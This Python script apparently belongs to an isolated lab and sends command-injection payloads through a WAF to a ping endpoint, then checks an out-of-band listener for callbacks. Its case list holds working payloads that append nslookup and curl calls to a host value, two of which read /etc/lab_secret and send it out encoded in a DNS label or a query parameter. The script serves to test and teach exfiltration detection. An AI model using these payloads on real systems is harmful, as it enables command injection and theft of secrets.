#!/usr/bin/env python3
"""
OOB callback validator for the ISOLATED LAB.

For each case it:
  1. sends a request through the WAF to the web server (front channel),
  2. records the WAF verdict + HTTP status,
  3. asks the OOB listener whether a DNS/HTTP callback carrying this case's unique
     token actually arrived (back channel),
  4. decides what the 200 really meant.

Conclusion rule:
    front 200 + NO oob hit   -> the server merely responded. No data left the host.
    front 200 + oob hit      -> the server made an outbound callback. Data left the host.
    WAF 403/406              -> blocked at the WAF, never reached the app.

Everything stays inside the lab network. No external systems are contacted.
"""
import base64
import sys
import time
import uuid
from urllib.parse import quote

import requests

WAF = "http://waf:8080"          # front door (WAF -> web server)
ADMIN = "http://172.28.0.10:8081"  # OOB listener query API
ZONE = "oob.lab"

GREEN, RED, YEL, DIM, RST = "\033[32m", "\033[31m", "\033[33m", "\033[2m", "\033[0m"


def b32(data: bytes) -> str:
    return base64.b32encode(data).decode().rstrip("=").lower()


def token():
    return "t" + uuid.uuid4().hex[:12]


def send(host_value: str):
    """Fire one /ping?host= request through the WAF. Return (status, waf_verdict, snippet)."""
    url = f"{WAF}/ping?host={quote(host_value, safe='')}"
    try:
        r = requests.get(url, timeout=15)
        server = r.headers.get("Server", "")
        verdict = "BLOCKED" if r.status_code in (403, 406) else "passed"
        return r.status_code, verdict, r.text[:80].replace("\n", " ")
    except requests.RequestException as e:
        return None, "error", str(e)[:80]


def oob_hits(tok: str, since: float):
    try:
        r = requests.get(f"{ADMIN}/hits", params={"token": tok, "since": since}, timeout=10)
        return r.json().get("hits", [])
    except requests.RequestException:
        return []


def run_case(name, host_value, expect_oob):
    tok = token()
    payload = host_value.format(tok=tok, zone=ZONE)
    t0 = time.time()
    status, verdict, snippet = send(payload)
    time.sleep(2.5)  # give the target time to make the callback
    hits = oob_hits(tok, since=t0)

    exfil = None
    for h in hits:
        if h.get("exfil"):
            exfil = h["exfil"]["decoded"]
            break

    if verdict == "BLOCKED":
        concl = f"{YEL}WAF blocked - never reached the app{RST}"
    elif hits:
        concl = f"{RED}OOB CALLBACK CONFIRMED ({len(hits)} hit(s)) - data left the host{RST}"
        if exfil:
            concl += f"  exfil={exfil!r}"
    else:
        concl = f"{GREEN}200 but NO callback - server merely responded{RST}"

    ok = "✓" if bool(hits) == expect_oob or verdict == "BLOCKED" else "?"
    print(f"\n[{ok}] {name}")
    print(f"    payload   : host={payload}")
    print(f"    front     : status={status}  waf={verdict}  {DIM}{snippet}{RST}")
    print(f"    back(OOB) : {len(hits)} hit(s) with token {tok}")
    print(f"    => {concl}")
    return {"name": name, "status": status, "waf": verdict, "oob_hits": len(hits), "exfil": exfil}


SECRET_CMD = "$(cat /etc/lab_secret)"

CASES = [
    # name, host= value (format slots: {tok} {zone}), expect_oob
    ("Control: benign ping (baseline)",
     "127.0.0.1", False),

    ("DNS callback (proves outbound DNS occurred)",
     "127.0.0.1; nslookup {tok}.{zone}", True),

    ("HTTP callback (proves outbound HTTP occurred)",
     "127.0.0.1; curl -s http://{tok}.{zone}/", True),

    ("DNS data exfiltration (smuggles the secret in a DNS label)",
     "127.0.0.1; nslookup $(cat /etc/lab_secret | base32 | tr -d '=' | tr A-Z a-z | head -c40).{tok}.{zone}",
     True),

    ("HTTP data exfiltration (smuggles the secret in a query param)",
     "127.0.0.1; curl -s http://{tok}.{zone}/?d=$(cat /etc/lab_secret | base64 | tr -d '\\n')",
     True),
]


def main():
    print("== OOB callback validation (isolated lab) ==")
    try:
        requests.get(f"{ADMIN}/reset", timeout=5)
    except requests.RequestException:
        print(f"{RED}cannot reach OOB listener admin at {ADMIN}{RST}")
        sys.exit(1)

    results = [run_case(*c) for c in CASES]

    print("\n== summary ==")
    print(f"{'case':<52}{'status':<8}{'waf':<9}{'oob':<5}")
    for r in results:
        print(f"{r['name'][:50]:<52}{str(r['status']):<8}{r['waf']:<9}{r['oob_hits']:<5}")
    print(
        "\nKey takeaway: a 200 on the front channel is identical for the benign baseline\n"
        "and for a successful exfiltration. Only the OOB listener (back channel) +\n"
        "packet capture distinguish 'responded' from 'actually sent data out'."
    )


if __name__ == "__main__":
    main()
